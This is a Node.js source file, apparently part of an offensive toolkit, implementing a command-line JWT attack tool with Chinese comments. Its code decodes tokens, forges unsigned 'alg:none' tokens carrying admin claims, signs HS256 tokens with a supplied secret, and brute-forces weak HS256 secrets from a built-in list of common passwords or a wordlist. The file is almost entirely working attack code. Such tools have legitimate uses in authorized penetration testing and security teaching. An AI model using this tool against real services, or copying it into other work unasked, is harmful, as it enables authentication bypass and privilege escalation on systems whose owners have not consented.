#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// jwt_tool.mjs — JWT 解码 / alg:none 伪造 / HS256 弱密钥爆破 / 签发（零依赖）
// 用法:
//   node tools/attacks/jwt_tool.mjs decode <token>
//   node tools/attacks/jwt_tool.mjs none <token> [--payload '{"sub":"admin","role":"admin"}']
//   node tools/attacks/jwt_tool.mjs sign --secret secret --payload '{"sub":"admin","role":"admin"}'
//   node tools/attacks/jwt_tool.mjs crack <token> --wordlist words.txt
import { createHmac } from "node:crypto";
import { readFileSync } from "node:fs";

const BUILTIN = ["secret", "password", "123456", "admin", "changeme", "jwt-secret", "changeme123", "secretkey", "mysecret", "jwt_secret", "qwerty", "12345678", "letmein"];

function b64urlDecode(s) {
  return Buffer.from(String(s).replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
}
function b64urlEncode(obj) {
  return Buffer.from(typeof obj === "string" ? obj : JSON.stringify(obj)).toString("base64url");
}
function decode(token) {
  const parts = String(token || "").trim().split(".");
  if (parts.length !== 3) throw new Error("not a JWT (expected 3 dot-separated parts)");
  return {
    header: JSON.parse(b64urlDecode(parts[0])),
    payload: JSON.parse(b64urlDecode(parts[1])),
    sig: parts[2],
    parts,
  };
}
function noneToken(token, mergePayloadJson) {
  const d = decode(token);
  const payload = Object.assign({}, d.payload, mergePayloadJson ? JSON.parse(mergePayloadJson) : {});
  return b64urlEncode({ alg: "none", typ: "JWT" }) + "." + b64urlEncode(payload) + ".";
}
function signHs256(payloadObj, secret, headerObj) {
  const header = headerObj || { alg: "HS256", typ: "JWT" };
  const h = b64urlEncode(header);
  const p = b64urlEncode(payloadObj);
  return h + "." + p + "." + createHmac("sha256", secret).update(h + "." + p).digest("base64url");
}

function parseFlags(argv) {
  const rest = [];
  const flags = {};
  for (let i = 0; i < argv.length; i += 1) {
    const a = argv[i];
    if (a === "--payload") flags.payload = argv[++i];
    else if (a === "--secret") flags.secret = argv[++i];
    else if (a === "--wordlist") flags.wordlist = argv[++i];
    else if (a === "--header") flags.header = argv[++i];
    else rest.push(a);
  }
  return { rest, flags };
}

const raw = process.argv.slice(2);
const { rest, flags } = parseFlags(raw);
const sub = rest[0] || "help";
const target = rest[1] || "";

if (sub === "help" || !sub) {
  console.log("用法: decode <token> | none <token> [--payload json] | sign --secret s --payload json | crack <token> [--wordlist file]");
  process.exit(0);
}

try {
  if (sub === "decode") {
    const d = decode(target);
    console.log(JSON.stringify({ header: d.header, payload: d.payload }, null, 2));
  } else if (sub === "none") {
    console.log(noneToken(target, flags.payload));
  } else if (sub === "sign") {
    if (!flags.secret) { console.error("--secret required"); process.exit(2); }
    const payload = JSON.parse(flags.payload || '{"sub":"admin","role":"admin","isAdmin":true}');
    const header = flags.header ? JSON.parse(flags.header) : undefined;
    console.log(signHs256(payload, flags.secret, header));
  } else if (sub === "crack") {
    const d = decode(target);
    if (d.header.alg !== "HS256") { console.error("only HS256 supported; alg=" + d.header.alg); process.exit(2); }
    const words = flags.wordlist
      ? readFileSync(flags.wordlist, "utf8").split(/\r?\n/).map((s) => s.trim()).filter(Boolean)
      : BUILTIN;
    let found = "";
    for (const w of words) {
      const sig = createHmac("sha256", w).update(d.parts[0] + "." + d.parts[1]).digest("base64url");
      if (sig === d.sig) { found = w; break; }
    }
    if (found) { console.log("CRACKED " + found); }
    else { console.log("NOT-FOUND tried=" + words.length); process.exit(1); }
  } else {
    console.error("unknown subcommand: " + sub);
    process.exit(2);
  }
} catch (e) {
  console.error("JWT-TOOL-FAIL " + String((e && e.message) || e));
  process.exit(1);
}
